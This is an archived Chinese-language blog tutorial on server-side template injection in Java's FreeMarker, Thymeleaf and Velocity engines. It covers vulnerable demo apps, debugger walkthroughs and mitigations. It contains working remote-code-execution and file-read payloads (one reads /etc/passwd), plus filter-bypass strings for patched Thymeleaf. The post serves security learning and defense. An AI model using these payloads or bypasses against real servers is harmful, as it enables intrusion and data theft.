---
title: Java中的模板注入
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/07/31/Java%E4%B8%AD%E7%9A%84%E6%A8%A1%E6%9D%BF%E6%B3%A8%E5%85%A5
published_at: '2025-07-31'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- SSTI
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:e16a79a62dcad852c8c9a72a9e30224aa7bf94ee7d0a49b01f3c47d8a96453de
---

> **原文标题**：Java中的模板注入
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/07/31/Java%E4%B8%AD%E7%9A%84%E6%A8%A1%E6%9D%BF%E6%B3%A8%E5%85%A5>
> **发布日期**：2025-07-31 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[Java ↗](/categories/Java/)

ON THIS PAGE

发布2025.07.31

更新2025.07.31

阅读**约 17 分钟**

标签**1**

## 前言

最近在审计系统的时候，复现一个SSTI模板注入的漏洞，感觉SSTI的危害程度挺高的，因为感觉不是很了解原理，所以详细来学习一下SSTI漏洞

## 模板注入漏洞

SSTI（服务器端模板注入），在模板引擎解析模板时，因为代码实现的不严谨，可以将恶意代码注入到模板中，从而达到执行任意代码的功能。

Java中常用的模板有三个：FreeMarker，Thymeleaf，Velocity。

### FreeMarker

FreeMarker 是一款Java语言编写的模板引擎，它是一种基于模板和程序动态生成的数据，动态生成输出文本（HTML网页，电子邮件，配置文件，源代码等）的通用工具。它不是面向最终用户的，而是一个Java类库，是一款程序员可以嵌入他们所开发产品的组件。

![Java中的模板注入](./images/01.webp)

#### FreeMarker基础

##### 总体结构

FreeMarker模板文件主要有以下四个部分构成：

1. 文本：直接输出的地方
2. 注释：使用`<#-- ... -->`格式作为注释，里面的内容不会输出
3. 插值：`${}`或`#{}`格式的部分，类似于占位符
4. FTL指令：FTL标签和HTML标签很相似，但是它们却是给FreeMarker的指示， 而且不会打印在输 出内容中

##### 插值

插值也叫Interpolation，即`${}`或`#{}`格式的部分，将使用数据模型中的部分替代输出（里面的表达式可以是所有种类的表达式）

插值只可以在两种位置使用：

- 文本区：`<h1>Hello ${name}</h1>`
- 字符串表达式：`<#include "/footer/${comppany}.html">`

以下面这个`.ftl`文件为例，`${name}`的数据就会从传参中拿，一般情况下对应通过`addAttribute`中传入的name参数

```html
<!DOCTYPE html>
<html lang="en">
  <head>
    <meta charset="UTF-8">
    <title>Hello ${name}!</title>
    <link href="/css/main.css" rel="stylesheet">
  </head>
  <body>
    <h2 class="hello-title">Hello ${name}!</h2>
    <script src="/js/main.js"></script>
  </body>
</html>
```

##### 内建函数

在FreeMarker中自带着很多的内建函数，在这些内建函数中，我们只关注一些相关危险函数：`api`、`new`

###### api内建函数

`value?api`提供了对value的API（通常为JavaAPI）的访问，例如：

- value?api?someJavaMethod
- value?api.someBeanProperty

只说很难理解，这里举一个例子：

当有一个Map放入数据模型时，模板中的`myMap.myMethod`基本上翻译成了`((Method) myMap.get("myMethod")).invoke(...)` ，因此我们不能调用`myMethod`。而`myMap?api.myMethod()`，就基本与`myMap.myMethod()`等价

**PS**：api_builtin_enabled为true时才可使用api函数，而该配置在2.3.22版本之后默认为false。

###### new内建函数

创建任意实现了TemplateModel接口的Java对象，同时在使用new的时候，还能够执行没有实现该接口类的静态初始化块。

在FreeMarker模板注入漏洞中，我们常用的有以下这两个类：

- freemarker.template.utility.JythonRuntime
- freemarker.template.utility.Execute

在`?`的左边可以指定一个字符串，为`TemplateModel`的全限定类名，使用方法如下：

```
<#assign word_wrapp "com.acmee.freemarker.WordWrapperDirective">new()>
<#assign word_wrapp_narrow ="com.acmee.freemarker.WordWrapperDirective">new(40)>
```

#### FreeMarker SSTI

SSTI的漏洞成因都是模板引擎的渲染导致的，想让Web服务器将HTML语句渲染为模板引擎，那么就需要现有HTML语句。

那么想将HTML传输到服务器上，有两种方法：

- 文件上传HTML
- 系统自带模板编辑功能

##### 环境搭建

环境搭建写的好麻烦呀…

在IDEA中创建SpringBoot项目

![Java中的模板注入](./images/02.webp)

选择导入SpringWeb和Freemarker依赖

![Java中的模板注入](./images/03.webp)

然后在`/src/main/resources/application.properties`文件中加下如下配置（端口想改哪里改哪里）

```
server.port=8888

# 模板后缀名
spring.freemarker.suffix=.ftl
# 文档类型
spring.freemarker.content-type=text/html
# 页面编码
spring.freemarker.charset=UTF-8
# 页面缓存
spring.freemarker.cache=false
# 模板路径
spring.freemarker.template-loader-path=classpath:/templates/
```

在`/src/main/resources/templates`目录下新建一个名为`index.ftl`的文件，内容如下

```html
<!DOCTYPE html>
<html lang="zh">
  <head>
    <meta charset="UTF-8">
    <title>FreeMarkerdemo</title>
  </head>
  <body>
    <table>
      <tr>
        <td>${user.id}</td>
        <td>${user.name}</td>
      </tr>
    </table>
  </body>
</html>
```

继续编写Controller

```java
package com.freemarker.demos.web;

import org.springframework.stereotype.Controller;
import org.springframework.ui.ModelMap;
import org.springframework.web.bind.annotation.RequestMapping;

import java.util.HashMap;
import java.util.Map;

@Controller
public class FreemarkerController {
    @RequestMapping("/freemarker/index")
    public String fmIndex(ModelMap modelMap) {
        Map<String, String> map = new HashMap<>();
        map.put("id", "88");
        map.put("name", "CurlySean");
        //给模板添加上面的属性值
        modelMap.addAttribute("user", map);
        return "index";
    }
}
```

启动项目即可，访问`http://127.0.0.1:8888/freemarker/index`，环境搭建成功

![Java中的模板注入](./images/04.webp)

##### 漏洞复现

在FreeMarker中SSTI，需要我们将paylaod插入到`.ftl`模板中，从个人触发漏洞，paylaod如下

```java
<#assign value="freemarker.template.utility.Execute"?new()>${value("Calc")}
```

![Java中的模板注入](./images/05.webp)

重启后访问，可以看到成功弹出计算器

![Java中的模板注入](./images/06.webp)

##### 漏洞分析

我们要分析的时MVC的思维，如何走到最终的危险类`freemarker.template.utility.Execute`中的

在`org.springframework.web.servlet.view.UrlBasedViewResolver#createView`处下一个断点，开始我们的调试之旅

这里viewName，应该就是我们的`return "index";`处，中间的判断都会跳过，我们继续跟进`super.create.createView(viewName,locale)`

![Java中的模板注入](./images/07.webp)

进一步跟进`loadView`以及`buildView`，先create一个View试图，再load进来，最后build即可

![Java中的模板注入](./images/08.webp)

![Java中的模板注入](./images/09.webp)

![Java中的模板注入](./images/10.webp)

跟进到最后`buildView`方法中，先看一下`this.instantiateView`方法，该方法new了一个`FreeMarkerView`类，然后进行了一些基础的赋值，将View Build了出来

![Java中的模板注入](./images/11.webp)

![Java中的模板注入](./images/12.webp)

回到`loadView`方法，`loadView`方法调用了`view.checkResource`方法

![Java中的模板注入](./images/13.webp)

跟进`view.checkResource`，在这个方法中做了两件事情：

1. 获取URL，判断URL是否为空
2. 获取Template，准备开始模板引擎的渲染

![Java中的模板注入](./images/14.webp)

获取URL没什么好说的，返回的url为`index.ftl`，层层跟进`this.getTemplate`

![Java中的模板注入](./images/15.webp)

首先做了一些参数的判断，然后调用`this.cache.getTemplate`，从cache中获取template（在设置模板时，会将其存储到cache中）

继续跟进`this.getTemplateInternal`

![Java中的模板注入](./images/16.webp)

前面做了一些判断，跟进`lookupTemplate`方法中，再跟进`this.templateLookupStrategy.lookup`，以及`lookupWithLocalizedThenAcquisitionStrategy`

![Java中的模板注入](./images/17.webp)

在`lookupWithLocalizedThenAcquisitionStrategy`中，就是真正寻找文件的地方了

while之前，将文件名以`.`为截断截取文件名和文件后缀

将locale拼接到文件名后，在与后缀拼接`index_zh_CN.ftl`，每次以最后一个`_`为截断进行截取，寻找模板，顺序为`index_zh_CN.ftl`，`index_zh.ftl`，`index.ftl`

![Java中的模板注入](./images/18.webp)

`this.lookupWithAcquisitionStrategy`的主要任务是，判断是否存在这个模板并获取模板

跟进

`this.lookupWithAcquisitionStrategy`，再跟进`lookupTemplateWithAcquisitionStrategy`，有一个`this.findTemplateSource(path)`

![Java中的模板注入](./images/19.webp)

层层跟进后，会将文件名和我们设置的模板目录进行拼接，并判断文件是否存在

![Java中的模板注入](./images/20.webp)

最后回到`getTemplate`方法中，这里`maybeTemp.getTemplate`方法，就从资源中获取到到了我们的模板内容

![Java中的模板注入](./images/21.webp)

接下来我们一步一步步出到`processHandlerException#render`方法中，走到`view.render`处，这里mv参数就可以看到我们所设置的参数

![Java中的模板注入](./images/22.webp)

层层跟进到`FreeMarkerView#doRender`方法内

![Java中的模板注入](./images/23.webp)

然后跟进`this.processTemplate`，继续层层跟入`template.process`

![Java中的模板注入](./images/24.webp)

`prcess`方法 是做了一个输出HTML文件或其他文件的工作，相当于渲染的最后一步。在该方法中，会对ftl的文件进行遍历，读取一些信息

![Java中的模板注入](./images/25.webp)

在读取到每一条 freeMarker 表达式语句或插值的时候，会二次调用 `visit` 方法，而 `visit` 方法又调用了 `element.accept`，跟进

在读取到`${user.id}`时，在accept方法中就可以获取到其对应的值了

![Java中的模板注入](./images/26.webp)

在读取到`<#assign value="freemarker.template.utility.Execute"?new()>`时，`accept`是这样的。

首先进行一系列的判断，判断`namespaceExp`是否为null，接着判断`this.operatorType`是否等于65536，后面我们跟进`eval`方法，在跟进`_eval`方法

在最后的`_eval`方法中，可以看到最后构造了一个`Execute`方法并返回

![Java中的模板注入](https://cdn.nlark.com/yuque/0/2025/png/44744277/1753777188629-a060b965-a3b4-448c-b6e2-e97a0e5a821a.png)

![Java中的模板注入](./images/27.webp)

![Java中的模板注入](./images/28.webp)

将构造好的`Execute`方法，与我们的参数`value`，一起put进去了`namespace`中

![Java中的模板注入](./images/29.webp)

在读取到`${value("Calc")}`中，根据以下调用栈进行跟进

```java
accept -> calculateInterpolatedStringOrMarkup -> eval -> _eval
```

![Java中的模板注入](./images/30.webp)

最后走到`_eval`中，获取到之前添加进namespace中的`value: Execute@9528`，拿到了`Execute`方法，最后调用`Execute("Calc")`

![Java中的模板注入](./images/31.webp)

最后走到`Execute#exec`中进行命令执行

![Java中的模板注入](./images/32.webp)

#### FreeMarker SSTI Bypass

目前的Poc是这样的，前面除了new，还简单说了一下api方法

```java
<#assign value="freemarker.template.utility.Execute"?new()>${value("Calc")}
```

根据这些，我们可以构造出一些其他的poc进行bypass操作

##### Poc1

```java
<#assign classLoader=object?api.class.protectionDomain.classLoader>
<#assign clazz=classLoader.loadClass("ClassExposingGSON")>
<#assign field=clazz?api.getField("GSON")>
<#assign gson=field?api.get(null)>
<#assign ex=gson?api.fromJson("{}", classLoader.loadClass("freemarker.template.utility.Execute"))>
${ex("Calc"")}
```

##### Poc2

```java
<#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder","Calc").start()}
```

##### Poc3

```java
<#assign value="freemarker.template.utility.JythonRuntime"?new()><@value>import os;os.system("calc")
```

##### Poc4

```java
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("Calc") }
```

##### Poc5(文件读取)

```java
<#assign is=object?api.class.getResourceAsStream("/Test.class")>
FILE:[<#list 0..999999999 as _>
    <#assign byte=is.read()>
    <#if byte == -1>
        <#break>
    </#if>
${byte}, </#list>]
```

```java
<#assign uri=object?api.class.getResource("/").toURI()>
<#assign input=uri?api.create("file:///etc/passwd").toURL().openConnection()>
<#assign is=input?api.getInputStream()>
FILE:[<#list 0..999999999 as _>
    <#assign byte=is.read()>
    <#if byte == -1>
        <#break>
    </#if>
${byte}, </#list>]
```

#### FreeMarker SSTI修复

从 2.3.17版本以后，官方版本提供了三种TemplateClassResolver对类进行解析：

1. UNRESTRICTED_RESOLVER：可以通过 ClassUtil.forName(className) 获取任何类。
2. SAFER_RESOLVER：不能加载 freemarker.template.utility.JythonRuntime、freemarker.template.utility.Execute、freemarker.template.utility.ObjectConstructor这三个类。
3. ALLOWS_NOTHING_RESOLVER：不能解析任何类。

可通过`freemarker.core.Configurable#setNewBuiltinClassResolver`方法设置TemplateClassResolver，从而限制通过new()函数对`freemarker.template.utility.JythonRuntime`、`freemarker.template.utility.Execute`、`freemarker.template.utility.ObjectConstructor`这三个类的解析。

```java
package freemarker;

import freemarker.cache.StringTemplateLoader;
import freemarker.core.TemplateClassResolver;
import freemarker.template.Configuration;
import freemarker.template.Template;

import java.io.IOException;
import java.io.OutputStreamWriter;
import java.io.StringWriter;
import java.util.HashMap;

public class freemarker_ssti {
    public static void main(String[] args) throws Exception {

        //设置模板
        HashMap<String, String> map = new HashMap<String, String>();
        String poc ="<#assign value=\"freemarker.template.utility.Execute\"?new()> ${ value(\"Calc\") }";
        System.out.println(poc);
        StringTemplateLoader stringLoader = new StringTemplateLoader();
        Configuration cfg = new Configuration();
        stringLoader.putTemplate("name",poc);
        cfg.setTemplateLoader(stringLoader);
        //cfg.setNewBuiltinClassResolver(TemplateClassResolver.SAFER_RESOLVER);
        //处理解析模板
        Template Template_name = cfg.getTemplate("name");
        StringWriter stringWriter = new StringWriter();

        Template_name.process(Template_name,stringWriter);

    }
}
```

### Thymeleaf

Thymeleaf 是一种用于 Web 和独立环境中的现代化服务器端 Java 模板引擎，它能够处理 HTML， XML，JavaScript，CSS 甚至纯文本。Thymeleaf 使用自然模板语法和预处理引擎，使得模板易于阅读， 修改和维护。Thymeleaf 是可扩展的，可以添加自定义标签和扩展函数，以实现自己的需求。

#### Thymeleaf基础

##### Thymeleaf语法基础

Thymeleaf表达式有以下类型

- `${}`：变量表达式——通常在实际应用中，一般是OGNL表达式或者SpEL表达式，如果集成了Spring，可以在上下文变量中执行
- `*{}`：选择表达式——类似于变量表达式，区别在于选择表达式是在当前选择的对象而不是整个上下文变量映射上执行
- `#{}`：Message（i18n）表达式——允许从外部源（例如`.properties`文件检索特定于语言环境的消息）
- `@{}`：链接表达式——一般用在应用程序中设置正确的URL路径（URL重写）
- `~{}`：片段表达式——Thymeleaf 3.X 版本新增的内容，片段表达式是一种表示标记片段并将其移动到模板周围的简单方法。正式由于这些表达式，片段可以被赋值，或者作为参数传递给其他模板等等

##### 表达式预处理

除了上述用于表达式处理的功能外，Thymeleaf还具有预处理表达式的能力。预处理是在处理正常表达式前完成的表达式的执行，允许修改最终将执行的表达式

预处理的表达式与普通表达式完全一样，但是被双下划线符号包围，例子如下：

首先变量表达式`${sel.code}`先被执行，如果结果为`ALL`，那么`__`之间的值`ALL`将被当作表达式的一部分被执行，这里会变为`#{selection.ALL}`

```
#{selection.__${sel.code}__}
```

#### Thymeleaf SSTI

Thymeleaf出现SSTI问题的主要原因是因为片段表达式，其本质为SPEL表达式注入。实际只有3.X版本的Thymeleaf才会收到影响，因为在2.X中`readerFragment`的核心处理方法为：

```java
protected void renderFragment(Set<String> markupSelectorsToRender, Map<String, ?> model, HttpServletRequest request, HttpServletResponse response) throws Exception {
    ...
    Configuration configuration = viewTemplateEngine.getConfiguration();
    ProcessingContext processingContext = new ProcessingContext(context);
    templateCharacterEncoding = getStandardDialectPrefix(configuration);
    StandardFragment fragment = StandardFragmentProcessor.computeStandardFragmentSpec(configuration, processingContext, viewTemplateName, templateCharacterEncoding, "fragment");
    if (fragment == null) {
        throw new IllegalArgumentException("Invalid template name specification: '" + viewTemplateName + "'");
    }
    ...
```

里面并没有3.X版本中对于片段表达式`~{}`的处理，因此也不会造成SSTI漏洞

SpringBoot默认引用thymeleaf版本对应如下：

| Spring Boot | Thymeleaf |
| --- | --- |
| 1.5.1.RELEASE | 2.1.5 |
| 2.0.0.RELEASE | 3.0.9 |
| 2.2.0.RELEASE | 3.0.11 |

##### 环境搭建

这里的漏洞环境使用这个项目环境：<https://github.com/veracode-research/spring-view-manipulation/>

以以下这个路径作为漏洞环境

```java
@GetMapping("/path")
public String path(@RequestParam String lang) {
    return "user/" + lang + "/welcome"; //template path is tainted
}
```

##### 漏洞复现

启动环境后，使用如下poc进行漏洞复现

```
http://127.0.0.1:8090/path?lang=__$%7bnew%20java.util.Scanner(T(java.lang.Runtime).getRuntime().exec(%22Calc%22).getInputStream()).next()%7d__::.x
```

![Java中的模板注入](./images/33.webp)

##### 漏洞分析

对于Thymeleaf中SSTI的分析，主要是分析SpringMVC对于thymeleaf的解析流程

大致流程参照下图

![Java中的模板注入](./images/34.webp)

在`DispatcherServlet#doService`下一个断点，因为`DispatcherServlet`时Spring对前端控制器的默认拦截器

![Java中的模板注入](./images/35.webp)

###### 获取handler

在`doService`方法中，前面会赋值一些属性，后面调用了`this.doDispath`方法

![Java中的模板注入](./images/36.webp)

跟进`this.doDispath`方法，这里的`this.getHanlder`会寻找我们访问路径所对应的Handler Mappings，再由Hanlder Mapping找到对应的Controller

![Java中的模板注入](./images/37.webp)

跟进`this.getHanlder`，在Handler Mappings中存在五个Handler，通过迭代器进行遍历，目的是找到匹配的Handler

![Java中的模板注入](./images/38.webp)

再次跟进`getHanlder`，然后层层跟入`getHandlerInternal`方法以及父类的`getHandlerInternal`方法

![Java中的模板注入](./images/39.webp)

进入`lookupHandlerMethod`，首先根据传入的`lookupPath`进行匹配对应的路径，如果无法通过URI直接匹配，则对所有注册的RequestMapping进行匹配

无法通过URI匹配的情况主要有三种

```
// ①在RequestMapping中定义的是PathVariable，如/user/detail/{id}；
// ②在RequestMapping中定义了问号表达式，如/user/?etail；
// ③在RequestMapping中定义了*或**匹配，如/user/detail/** // No choice but to go through all mappings...
```

![Java中的模板注入](./images/40.webp)

###### 获取Controller

获取到匹配结果后，new了一个comparator，然后对匹配的结果进行排序，来获取相似度最高的（`get(0)`），如果存在两个匹配结果重合度一致时，就会抛出异常

![Java中的模板注入](./images/41.webp)

这里可以看到，匹配到的时`GET /path`

![Java中的模板注入](./images/42.webp)

回到`DispatherServlet`中，向下跟，跟进`getHandlerAdpter`方法中，这个方法的目的是找到目标处理器的适配器

通过迭代器遍历`handlerAdapters`，判断该`adapter`是否支持该`handler`，如果支持则返回该`adapter`

![Java中的模板注入](./images/43.webp)

![Java中的模板注入](./images/44.webp)

###### 获取ModelAndView

再次回到`DispatherServlet`，调用了`ha.handle`，实现执行Controller中（Handler）的方法，并返回ModelAndView试图

![Java中的模板注入](./images/45.webp)

跟进`handle`方法，继续跟进`this.handleInternal`，跟进至`this.invokeHandlerMethod`方法，就到了真正的业务方法

这里的`handlerMethod`其实就是`ThymeleafController#path(String)`，通过调用`this.createInvocableHandlerMethod`，将`handlerMethod`包装成一个`ServletInvocableHandlerMethod`类，让其具有invoke的执行能力

![Java中的模板注入](./images/46.webp)

后续会给`invocableMethod`的各大属性赋值，赋值后new了一个`ModelAndViewContainer对象`，后面的所有值都会保存到这一个对象中

![Java中的模板注入](./images/47.webp)

继续往下走，调用了`invocableMethod.invokeAndHandle`，这个方法的作用是获取`returnValueHandlers`

![Java中的模板注入](./images/48.webp)

进入`this.invokeForRequest`首先获取参数，然后调用`this.doInvoke`，层层跟进`invoke`，最后调用`invokeImpl`，根据参数的个数来invoke调用

![Java中的模板注入](./images/49.webp)

![Java中的模板注入](./images/50.webp)

![Java中的模板注入](./images/51.webp)

这样就走到了我们的`HelloController`处

![Java中的模板注入](./images/52.webp)

return返回后，回到`RequestMappingHandlerAdapter#invokeHandlerMethod`，后面调用`this.getModelAndView`获取ModelAndView对象

![Java中的模板注入](./images/53.webp)

###### ViewResolver与渲染

获取到ModelAndView后，应该就要进行模板的渲染操作了，回到`DispatcherServlet#doDispatch`

下面调用`mappedHandler.applyPostHandle`，该方法会遍历Interceptor，调用其`postHandler`方法

![Java中的模板注入](./images/54.webp)

![Java中的模板注入](./images/55.webp)

遍历结束后，会调用`this.processDispatchResult`方法，在这里对Dispath的结果进行加工处理，在判断完`ModelAndView`不为空后，就会调用`this.render`

![Java中的模板注入](./images/56.webp)

跟进`this.reader`方法，前面会进行一些国际化的判断，获取viewName，这里的viewName就是我们Controller中return的东西，如果我们的模板是`FreeMarker`，那么view就是`FreeMarkerView`，如果是`Thymeleaf`，那么view就是`ThymeleafView`

![Java中的模板注入](./images/57.webp)

继续跟进`view.render`中，也就是`ThymeleafView.render`方法，继续跟进`this.renderFragment`。在第一个标记部分，会判断我们的`viewTemplateName`中是有存在`::`，如果不存在则不做解析处理

![Java中的模板注入](./images/58.webp)

继续向下跟进`parser.parseExpression`处，这里就对我们输入的字符串进行了处理（传入的字符串会进行拼接`~{......}`，也就是传入片段表达式中），再`standardExpressionPreprocessor.preprocess`

首先判断input中是否存在`_`字符，没有则不做解析，接着调用`matcher`进行匹配`__`，并提取`__`中间的内容

![Java中的模板注入](./images/59.webp)

继续向下走，就到了`expression.execute`方法处，这里解析并执行我们的SPEL表达式

![Java中的模板注入](./images/60.webp)

#### Thymeleaf SSTI Bypass

##### 传参检测与绕过

我们正常攻击时，使用的Poc是这样的

```
__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("touch executed").getInputStream()).next()}__::.x
```

在Thymeleaf 3.0.12中，对这个漏洞做了修复

![Java中的模板注入](./images/61.webp)

在调用表达式时，会经过以下函数的判断

倒序检测是否包含wen、在`(`的左右是否包含`T`字符，如果包含的话，那么就认为找到了一个实例化的对象，返回true，从而阻止该表达式的执行

```java
public static boolean containsSpELInstantiationOrStatic(final String expression) {

    final int explen = expression.length();
    int n = explen;
    int ni = 0; // index for computing position in the NEW_ARRAY
    int si = -1;
    char c;
    while (n-- != 0) {

        c = expression.charAt(n);

        if (ni < NEW_LEN
            && c == NEW_ARRAY[ni]
            && (ni > 0 || ((n + 1 < explen) && Character.isWhitespace(expression.charAt(n + 1))))) {
            ni++;
            if (ni == NEW_LEN && (n == 0 || !Character.isJavaIdentifierPart(expression.charAt(n - 1)))) {
                return true; // we found an object instantiation
            }
            continue;
        }

        if (ni > 0) {
            n += ni;
            ni = 0;
            if (si < n) {
                // This has to be restarted too
                si = -1;
            }
            continue;
        }

        ni = 0;

        if (c == ')') {
            si = n;
        } else if (si > n && c == '('
                   && ((n - 1 >= 0) && (expression.charAt(n - 1) == 'T'))
                   && ((n - 1 == 0) || !Character.isJavaIdentifierPart(expression.charAt(n - 2)))) {
            return true;
        } else if (si > n && !(Character.isJavaIdentifierPart(c) || c == '.')) {
            si = -1;
        }

    }
    return false;
}
```

如果要绕过这个函数的话，就需要满足：

1. 表达式中不能包含new关键字
2. 在`(`左边的字符不是`T`

那么可以通过在`T`和`(`中间添加一个字符，来绕过检测，但是不能使原有的表达式出现问题，可以利用的包括`%20`，`%0a`，`%09`，`%0d`

```java
__${T%20(%0ajava.lang.Runtime%09).%0dgetRuntime%0a(%09)%0d.%00exec('calc')}__::.x
```

##### url中的ThymeleafSSTI

根据spring boot定义，如果controller无返回值，则以GetMapping的路由为视图名称。当然，对于每个http请求来讲，其实就是将请求的url作为视图名称，调用模板引擎去解析

```java
@GetMapping("/doc/{document}")
public void getDocument(@PathVariable String document) {
    log.info("Retrieving " + document);
    //returns void, so view name is taken from URI
}
```

同样在3.0.12版本也被修复了，官方说明如下

> 如果视图名称包含在 URL 的路径或参数中，请避免将视图名称作为片段表达式执行

意思是：如果视图的名字和path一致的话，那么就会经过`SpringRequestUtils.java`中`checkViewNameNotInRequest`方法的检测

![Java中的模板注入](./images/62.webp)

想要绕过的话，我们可以想办法让 视图的名字和path 不一致，就可以绕过检测

这里直接将两个Poc拿出来，不进行分析了：

###### Poc1

在home的后面加上一个`;`

```java
home;/__${t(java.lang.runtime).getruntime().exec("open-acalculator")}__::.x
```

###### Poc2

添加一个`/`字符

```java
home//__${t(java.lang.runtime).getRuntime().exec("open-acalculator")}__::.x
```

#### ThymeleafSSTI无回显

出现的场景为在片段选择器`templatename::selector`下。fragment中payload前有`::`，所以payload在selector位置会抛出异常，虽然无法回显成功，但是命令依旧可以执行

```java
@GetMapping("/path")
public String path(@RequestParam String lang) {
    return "user/" + lang + "/welcome"; //template path is tainted
}

@GetMapping("/fragment")
public String fragment(@RequestParam String section) {
    return "welcome :: " + section; //fragment is tainted
}
```

#### Thymeleaf中SSTI的防御

防御方法如下：

- 配置`@ResponseBody`或`@RestController`，配置以上注解后就不会进行View解析而是直接返回
- 在方法参数中加上`HttpServletResponse`参数，spring会认为以及处理了response响应而不再进行试图解析
- 在返回值前面加上`redirect:`，交给`RedirectView`处理

### Velocity

Velocity 是一个基于 Java 的模板引擎。它允许任何人使用简单但功能强大的模板语言来引用 Java 代码中 定义的对象。

#### Velocity基础

##### Velocity语法基础

- `#`关键字：Velocity关键字都是用`#`开头的，如`#set`、`#if`、`#else`、`#end`、`#foreach`等
- `$`变量：在Velocity中，变量都是以`$`开头的，如`$name`、`$msg`等
- `set`指令：`#set`指令用于设置引用的值，一个值可以被赋给一个变量引用或属性引用，如`#set{ $name = "sean" }`、`#set{ $person.name = $username }`
- 方法：方法在Java中被定义，由`$`、标识符、方法体组成，如`$customer.getAddress()`、`$page.setTitle( "My home" )`

#### Velocity SSTI

##### 环境搭建

创建一个SpringBoot项目，选择导入SpringWeb依赖

然后向项目中导入`Velocity`依赖

```xml
<dependency>
  <groupId>org.apache.velocity</groupId>
  <artifactId>velocity</artifactId>
  <version>1.7</version>
</dependency>
```

Velocity模板中，有两种触发方式，这里我们创建两个Controller

###### evaluate触发

evaluate方法使用VelocityEngine的evaluate方法来执行Velocity模板的渲染，evaluate方法的基本语法如下

```java
public boolean evaluate(Writer writer, Context context, String logTag, String instring)
//writer：输出结果的写入器，用于将生成的结果写入指定位置
//context：上下文数据，用于替换模板中的占位符数据
//logTag：日志标签，用于在日志中区分不同的evaluate调用
//instring：待处理的Velocity模板字符串
```

漏洞Demo如下，获取用户输入，并放入VelocityContext中进行渲染，如果没有接收的是恶意payload，就会造成任意代码执行。

```java
package com.velocity.demos.web;

import org.apache.velocity.VelocityContext;
import org.apache.velocity.app.Velocity;
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.GetMapping;

import java.io.StringWriter;

@Controller
public class VelocityEvaluate {
    @GetMapping("/velocityevaluate")
    public void velocity(String template) {
        Velocity.init();
        VelocityContext context = new VelocityContext();
        context.put("author", "powerful");
        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
}
```

###### merge触发

merge 方法用于将 Velocity 模板字符串与上下文数据进行组合并生成最终结果，merge方法的基本语法如下

```java
public void merge(Template template, Context context, Writer writer)
//template：待处理的Velocity模板
//contexxt：上下文数据，用于替换模板中占位符的数据
//writer：输出结果的写入器，用于将生成的结果写入到指定位置
```

```java
package com.velocity.demos.web;

import org.apache.velocity.VelocityContext;
import org.apache.velocity.runtime.RuntimeServices;
import org.apache.velocity.runtime.RuntimeSingleton;
import org.apache.velocity.runtime.parser.node.SimpleNode;
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.ResponseBody;

import java.io.IOException;
import java.io.StringReader;
import java.io.StringWriter;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.text.ParseException;

@Controller
public class VelocityMerge {
    @RequestMapping("/velocitymerge")
    @ResponseBody
    public String velocity2(@RequestParam(defaultValue = "username")String username) throws IOException, ParseException,org.apache.velocity.runtime.parser.ParseException {
        String templateString = new String(Files.readAllBytes(Paths.get("C:\\tmp\\template.vm")));
        templateString = templateString.replace("<USERNAME>", username);
        StringReader reader = new StringReader(templateString);
        VelocityContext ctx = new VelocityContext();
        ctx.put("name", "Curlysean");
        ctx.put("phone", "13888888888");
        ctx.put("email", "sean@test.com");
        StringWriter out = new StringWriter();
        org.apache.velocity.Template template = new org.apache.velocity.Template();
        RuntimeServices runtimeServices = RuntimeSingleton.getRuntimeServices();
        SimpleNode node = runtimeServices.parse(reader, String.valueOf(template));
        template.setRuntimeServices(runtimeServices);
        template.setData(node);
        template.initDocument();
        template.merge(ctx, out);
        return out.toString();
    }
}
```

在`C:\tmp\template.vm`中，写入我们的攻击payload

```
#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("calc")
```

##### 漏洞复现

漏洞复现以evaluate方法漏洞Demo为例，当我们访问以下URL时，就会触发我们的SSTI（这里的环境不是很好，所以会爆500错误，正常会回显模板渲染的结果，别太在意哈）

```
http://127.0.0.1:8080/velocityevaluate?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22calc%22)
```

![Java中的模板注入](./images/63.webp)

##### 漏洞分析

在evaluate方法处，下一个断点，跟进去看一看具体的调用流程

![Java中的模板注入](./images/64.webp)

层层跟入`evaluate`方法，走到`RuntimeInstance#evaluate`中，到这里我们传入的String类型的字符串，转换成了Reader类，在`this.parse`处解析成`nodeTree`（可以自己调试着看一看，跟数据结构有点关系）。

最后调用`this.render`方法，传入`nodeTree`，进行渲染操作

![Java中的模板注入](./images/65.webp)

跟进`this.render`方法，首先调用`nodeTree.init`对节点树进行初始化，然后调用`nodeTree.render`将节点树渲染到解析器中

![Java中的模板注入](./images/66.webp)

跟进到`nodeTree.render`方法中，使用for循环遍历所有的字节点，通过`jjtGetChild(i)`方法来获取第i个子节点，并调用render方法来渲染子节点。子节点同时也有可能是子节点树，for循环遍历的时候同时也在递归渲染。

![Java中的模板注入](./images/67.webp)

在遍历到第三个节点的时候，跟进去，首先经过一系列判断，走到`this.execute`方法处，即`ASTMethod#execute`，这里继续调用子节点树节点的`execute`方法

![Java中的模板注入](./images/68.webp)

继续进入，就到了`method.invoke`执行反射方法调用的地方，将执行的返回的obj返回，作为下一个调用下一个方法的对象

应该到这里就能理解了，先执行`'e'.getClass`，返回`java.lang.String`，再调用`java.lang.String`的`forName("java.lang.Runtime")`，以此类推……

![Java中的模板注入](./images/69.webp)

